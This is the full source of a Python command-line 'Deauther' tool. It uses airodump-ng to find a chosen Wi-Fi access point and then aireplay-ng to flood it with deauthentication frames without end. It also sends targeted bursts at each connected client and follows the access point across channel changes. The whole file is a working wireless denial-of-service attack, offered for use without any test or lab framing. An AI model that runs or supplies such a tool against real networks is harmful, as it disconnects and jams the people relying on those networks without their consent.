#!/usr/bin/env python3
"""Deauther command-line entry point.

Requires Python 3.8 or later. Set SETTINGS_FILE to use a custom INI file.
"""

import argparse
import configparser
import csv
import glob
import os
from pathlib import Path
import shutil
import signal
import subprocess
import sys
import tempfile
import time


SETTINGS = {
    "SCAN_TIMEOUT": "20",
    "QUICK_CONFIRM": "5",
    "SLEEP_BETWEEN": "0.5",
    "CLIENT_ROUND_SECS": "10",
    "CLIENT_CMD_TIMEOUT": "10",
    "CLIENT_DEAUTH_COUNT": "5",
    "CLIENT_READD_GRACE_SECS": "0",
}
DEFAULT_IFACES = ("wlan0", "wlan1", "wlan0mon")


def load_config():
    override = os.environ.get("SETTINGS_FILE")
    path = Path(override) if override else Path(__file__).with_name("deauther.ini")
    config = configparser.ConfigParser(interpolation=None)
    if override or path.exists():
        with path.open(encoding="utf-8") as stream:
            config.read_file(stream)
        if not config.has_section("deauther"):
            raise ValueError(f"{path} must contain a [deauther] section")

    section = config["deauther"] if config.has_section("deauther") else {}
    interfaces = DEFAULT_IFACES
    if "DEFAULT_IFACES" in section:
        interfaces = tuple(name.strip() for name in section["DEFAULT_IFACES"].split(",") if name.strip())

    values = {}
    for key, default in SETTINGS.items():
        value = os.environ.get(key) or section.get(key, default)
        try:
            values[key] = float(value)
        except ValueError as error:
            raise ValueError(f"{key} must be a number, got {value!r}") from error
    return values, interfaces


def quiet_command(*args):
    try:
        return subprocess.run(args, capture_output=True, text=True, check=False)
    except FileNotFoundError:
        return subprocess.CompletedProcess(args, 127, "", "")


def iface_exists(ifc):
    return quiet_command("ip", "link", "show", "dev", ifc).returncode == 0


def get_iface_type(ifc):
    info = quiet_command("iw", "dev", ifc, "info").stdout
    return next((line.split()[1] for line in info.splitlines()
                 if line.split()[:1] == ["type"] and len(line.split()) >= 2), "")


def ensure_monitor(ifc):
    if get_iface_type(ifc) == "monitor":
        return True
    print(f"[*] Switching {ifc} to monitor mode...")
    quiet_command("ip", "link", "set", ifc, "down")
    if quiet_command("iw", "dev", ifc, "set", "type", "monitor").returncode:
        print(f"[!] Failed to set {ifc} to monitor mode", file=sys.stderr)
        return False
    quiet_command("ip", "link", "set", ifc, "up")
    mode = get_iface_type(ifc)
    if mode != "monitor":
        print(f"[!] Monitor mode verification failed on {ifc} (type={mode})", file=sys.stderr)
    return mode == "monitor"


def channel_to_freq(ch):
    if ch == 14:
        return 2484
    if 1 <= ch <= 13:
        return 2412 + (ch - 1) * 5
    return 5000 + ch * 5


def iw_set_channel(ifc, ch):
    base = ("iw", "dev", ifc, "set")
    return any(quiet_command(*base, *args).returncode == 0 for args in (
        ("channel", str(ch)), ("freq", str(channel_to_freq(ch))),
        ("channel", str(ch), "HT20"),
    ))


def kill_group_strong(process):
    if process is None or process.poll() is not None:
        return
    for sig, timeout in ((signal.SIGINT, 0.1), (signal.SIGTERM, 0.1), (signal.SIGKILL, 1)):
        try:
            os.killpg(process.pid, sig)
            process.wait(timeout=timeout)
            return
        except ProcessLookupError:
            process.poll()
            return
        except subprocess.TimeoutExpired:
            continue


def parse_csv(path, want_bssid, want_ssid):
    if path is None:
        return None, set()
    ap, clients, section = None, set(), None
    try:
        with path.open(newline="", errors="replace") as stream:
            for row in csv.reader(stream):
                if not row:
                    continue
                if row[0] in ("BSSID", "Station MAC"):
                    section = row[0]
                    continue
                if section == "BSSID" and ap is None and len(row) >= 14:
                    bssid = row[0].strip().upper()
                    if (not want_bssid or want_bssid == bssid) and (
                            not want_ssid or want_ssid == row[13].strip()):
                        channel = row[3].strip()
                        ap = (bssid, int(channel) if channel.isdecimal() else None)
                if section == "Station MAC" and ap and len(row) >= 6:
                    if row[0].strip() and row[5].strip().upper() == ap[0]:
                        clients.add(row[0].strip().upper())
    except FileNotFoundError:
        return None, set()
    return ap, clients


def human_uptime(seconds):
    parts = []
    for unit, size in (("y", 31536000), ("w", 604800), ("d", 86400),
                       ("h", 3600), ("m", 60), ("s", 1)):
        count, seconds = divmod(seconds, size)
        if count:
            parts.append(f"{count}{unit}")
    return " ".join(parts) or "0s"


class Scanner:
    def __init__(self, args, settings, instance_dir):
        self.args = args
        self.settings = settings
        self.instance_dir = instance_dir
        self.csv_prefix = instance_dir / "scan"
        self.log_path = instance_dir / "aireplay.log"
        self.started_at = time.monotonic()
        self.known_bssid = args.bssid
        self.known_ch = None
        self.current = None
        self.scanner = None
        self.deauth = None
        self.client_process = None
        self.client_deadline = 0
        self.client = None
        self.status = {"OK": 0, "IGNORED": 0, "TIMEOUT": 0}
        self.unknown_ch_streak = 0
        self.total_count = self.ch_count = self.log_pos = 0
        self.round_next_ts = None
        self.pending_clients = set()
        self.clients = []
        self.last_test = {}
        self.next_title = self.started_at
        self.next_stop_check = self.started_at + 5
        self.exit_reason = None
        self.target_label = "/".join(filter(None, (args.ssid, args.bssid)))

    def service(self):
        now = time.monotonic()
        if self.args.stopfile and now >= self.next_stop_check:
            self.next_stop_check = now + 5
            if glob.glob(self.args.stopfile):
                print(f"[*] Stopfile match ({self.args.stopfile}), terminating.")
                self.exit_reason = "INT"
        if self.exit_reason:
            return
        if self.deauth is not None:
            with self.log_path.open(errors="replace") as log:
                log.seek(self.log_pos)
                while line := log.readline():
                    if not line.endswith("\n"):
                        break
                    self.log_pos = log.tell()
                    if "Waiting for beacon frame" in line and self.ch_count == 0:
                        print("[AIREPLAY] Waiting for beacon...")
                    if "Sending DeAuth" in line:
                        if self.ch_count == 0:
                            print("[AIREPLAY] Deauths started.")
                        self.ch_count += 1
                        self.total_count += 1
        if now >= self.next_title and sys.stdout.isatty():
            self.next_title = now + 0.5
            channel = self.current[1] if self.current else "-"
            uptime = human_uptime(int(now - self.started_at))
            print(
                f"\033]0;Deauther | Target: {self.target_label} | CH: {channel} "
                f"D: {self.total_count} CHD: {self.ch_count} | OK: {self.status['OK']} "
                f"IG: {self.status['IGNORED']} F: {self.status['TIMEOUT']} | Uptime: {uptime}\007",
                end="", flush=True,
            )
        self.service_client_round(now)

    def pause(self, seconds):
        deadline = time.monotonic() + seconds
        while not self.exit_reason:
            self.service()
            remaining = deadline - time.monotonic()
            if remaining <= 0 or self.exit_reason:
                break
            time.sleep(min(remaining, 0.1))

    def discover(self, timeout, channel=None):
        if not ensure_monitor(self.args.iface):
            return "TIMEOUT", None, set()
        for old_csv in self.instance_dir.glob("scan-*.csv"):
            old_csv.unlink(missing_ok=True)
        cmd = ["airodump-ng", "--output-format", "csv", "--write-interval", "1",
               "-w", str(self.csv_prefix)]
        cmd.extend(("--channel", str(channel)) if channel is not None else ("--band", "abg"))
        if self.known_bssid:
            cmd.extend(("--bssid", self.known_bssid))
        cmd.append(self.args.iface)
        self.scanner = subprocess.Popen(cmd, start_new_session=True,
                                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        deadline = time.monotonic() + timeout
        saw_unknown = False
        try:
            while not self.exit_reason:
                path = max(self.instance_dir.glob("scan-*.csv"), default=None,
                           key=lambda file: file.stat().st_mtime_ns)
                ap, clients = parse_csv(path, self.known_bssid, self.args.ssid)
                if ap and ap[1] is not None:
                    return "OK", ap, clients
                saw_unknown |= ap is not None
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    break
                self.pause(min(0.3, remaining))
            return ("IGNORED" if saw_unknown else "TIMEOUT"), None, set()
        finally:
            kill_group_strong(self.scanner)
            self.scanner = None

    def start_deauth(self, ap):
        bssid, channel = ap
        iface = self.args.iface
        print(f"[AIREPLAY] Waiting for beacon on ch {channel} for {bssid}...")
        if not iw_set_channel(iface, channel):
            print(f"[!] Failed to set channel {channel} (kernel may report disabled).")
            print("[!!] Setting channel to 11")
            iw_set_channel(iface, 11)
        self.ch_count = self.log_pos = 0
        with self.log_path.open("wb") as log:
            self.deauth = subprocess.Popen(
                ["stdbuf", "-oL", "-eL", "aireplay-ng", "--deauth", "0", "-a", bssid, iface],
                start_new_session=True, stdout=log, stderr=subprocess.STDOUT,
            )
        self.current = ap
        self.round_next_ts = time.monotonic() + self.settings["CLIENT_ROUND_SECS"]
        print(f"[*] Deauth started on ch {channel} for {bssid}")

    def stop_deauth(self):
        if self.client_process is not None:
            print("[*] Stopping client deauth round...")
        kill_group_strong(self.client_process)
        self.client_process = self.client = None
        self.pending_clients.clear()
        self.clients.clear()
        if self.deauth is not None:
            print("[*] Stopping deauth...")
        kill_group_strong(self.deauth)
        self.deauth = self.current = self.round_next_ts = None

    def service_client_round(self, now):
        if self.client_process is None:
            return
        timeout = self.settings["CLIENT_CMD_TIMEOUT"]
        if self.client_process.poll() is None:
            if now < self.client_deadline:
                return
            print(f"[CLIENT] Timeout: {self.client} ({timeout:g}s) - killing")
            kill_group_strong(self.client_process)
        self.last_test[self.client] = int(time.time())
        print(f"[CLIENT] Deauth end: {self.client}")
        self.client_process = self.client = None
        self.run_client_once()

    def run_client_once(self):
        if not self.clients:
            print("[CLIENT] Round end")
            return
        self.client = self.clients.pop(0)
        count = f"{self.settings['CLIENT_DEAUTH_COUNT']:g}"
        bssid, ch = self.current
        print(f"[CLIENT] Deauth start: {self.client} ({count} pkts)")
        self.client_process = subprocess.Popen(
            ["aireplay-ng", "--deauth", count, "-a", bssid, "-c", self.client, self.args.iface], start_new_session=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        self.client_deadline = time.monotonic() + self.settings["CLIENT_CMD_TIMEOUT"]

    def run(self):
        while not self.exit_reason:
            if not ensure_monitor(self.args.iface):
                print("[!] Monitor mode unavailable... retrying...")
                self.pause(1)
                continue
            mode, ap, clients = "TIMEOUT", None, set()
            if self.known_ch is not None:
                print(f"[AP DISCOVERY] Checking channel {self.known_ch}...")
                mode, ap, clients = self.discover(self.settings["QUICK_CONFIRM"], self.known_ch)
            if mode == "TIMEOUT" and not self.exit_reason:
                timeout = self.settings["SCAN_TIMEOUT"]
                print(f"[AP DISCOVERY] Scanning 2.4 and 5 GHz (up to {timeout:g}s)...")
                mode, ap, clients = self.discover(timeout)
            if self.exit_reason:
                break
            self.status[mode] += 1
            if mode == "OK":
                self.known_bssid, self.known_ch = ap
                self.unknown_ch_streak = 0
                if self.current != ap:
                    if self.current:
                        old_bssid, old_ch = self.current
                        if old_ch != ap[1]:
                            print(f"[*] Channel changed: {old_ch} -> {ap[1]}. Restarting deauth...")
                        else:
                            print(f"[*] Target BSSID changed: {old_bssid} -> {ap[0]}. Restarting deauth...")
                        self.stop_deauth()
                    self.start_deauth(ap)
            elif mode == "IGNORED":
                self.unknown_ch_streak += 1
                print(f"[AP DISCOVERY] Found the AP with an unknown channel. Streak={self.unknown_ch_streak}")
                if self.unknown_ch_streak >= 2:
                    print("[SCAN] Two consecutive unknown channels. Stopping deauth.")
                    self.stop_deauth()
            else:
                self.unknown_ch_streak = 0
                print("[AP DISCOVERY] The requested AP was not found.")
                self.stop_deauth()
            if self.current and self.client_process is None:
                now = time.monotonic()
                grace = self.settings["CLIENT_READD_GRACE_SECS"]
                self.pending_clients.update(
                    c for c in clients if time.time() - self.last_test.get(c, 0) >= grace
                )
                if now >= self.round_next_ts:
                    self.clients = sorted(self.pending_clients)
                    self.pending_clients.clear()
                    self.round_next_ts = now + self.settings["CLIENT_ROUND_SECS"]
                    if self.clients:
                        print(f"[CLIENT] Round start: {len(self.clients)} client(s)")
                        self.run_client_once()
            self.pause(self.settings["SLEEP_BETWEEN"])


def main():
    parser = argparse.ArgumentParser(description="Scan a target AP by BSSID or SSID.")
    parser.add_argument("-bssid", default="", help="target access point MAC")
    parser.add_argument("-ssid", default="", help="target access point SSID")
    parser.add_argument("-i", dest="iface", help="monitor-capable interface")
    parser.add_argument("-stopfile", metavar="GLOB", help="stop when a file matches this glob")
    parser.add_argument("-e", dest="error_log", action="store_true", help="log exit status to stderr")
    if len(sys.argv) == 1:
        parser.print_help()
        return 0
    args = parser.parse_args()
    if not (args.bssid or args.ssid):
        parser.error("provide at least one of -bssid or -ssid")
    args.bssid = args.bssid.upper()
    try:
        settings, interfaces = load_config()
    except (ValueError, OSError, configparser.Error) as error:
        print(f"[!] Could not load configuration: {error}", file=sys.stderr)
        return 1
    for command in ("ip", "iw", "airodump-ng", "aireplay-ng", "stdbuf"):
        if shutil.which(command) is None:
            print(f"Missing command: {command}", file=sys.stderr)
            return 1
    if not args.iface:
        args.iface = next((name for name in interfaces if iface_exists(name)), None)
    if args.iface is None or not iface_exists(args.iface):
        print(f"[!] Interface {args.iface or ', '.join(interfaces)} not found", file=sys.stderr)
        return 1
    with tempfile.TemporaryDirectory(prefix=f"deauther.{int(time.time())}.{os.getpid()}.") as directory:
        scanner = Scanner(args, settings, Path(directory))

        def request_exit(signum, _frame):
            scanner.exit_reason = signal.Signals(signum).name[3:]

        for sig in (signal.SIGINT, signal.SIGTERM):
            signal.signal(sig, request_exit)
        print(
            f"[INIT] Instance dir: {directory}\n"
            f"[INIT] Interface   : {args.iface}\n"
            f"[INIT] Target BSSID: {args.bssid or '<none>'}\n"
            f"[INIT] Target SSID : {args.ssid or '<none>'}"
        )
        if args.stopfile:
            print(f"[INIT] Stopfile glob: {args.stopfile}")
        status = 0
        try:
            scanner.run()
        except (OSError, ValueError, subprocess.SubprocessError) as error:
            print(f"[!] {error}", file=sys.stderr)
            scanner.exit_reason = "ERR"
            status = 1
        finally:
            print("[*] Cleaning up and exiting...")
            kill_group_strong(scanner.scanner)
            scanner.stop_deauth()
        if args.error_log:
            print(f"[EXIT] EXIT ({scanner.exit_reason or 'EXIT'}, status={status})", file=sys.stderr)
        return status


if __name__ == "__main__":
    raise SystemExit(main())
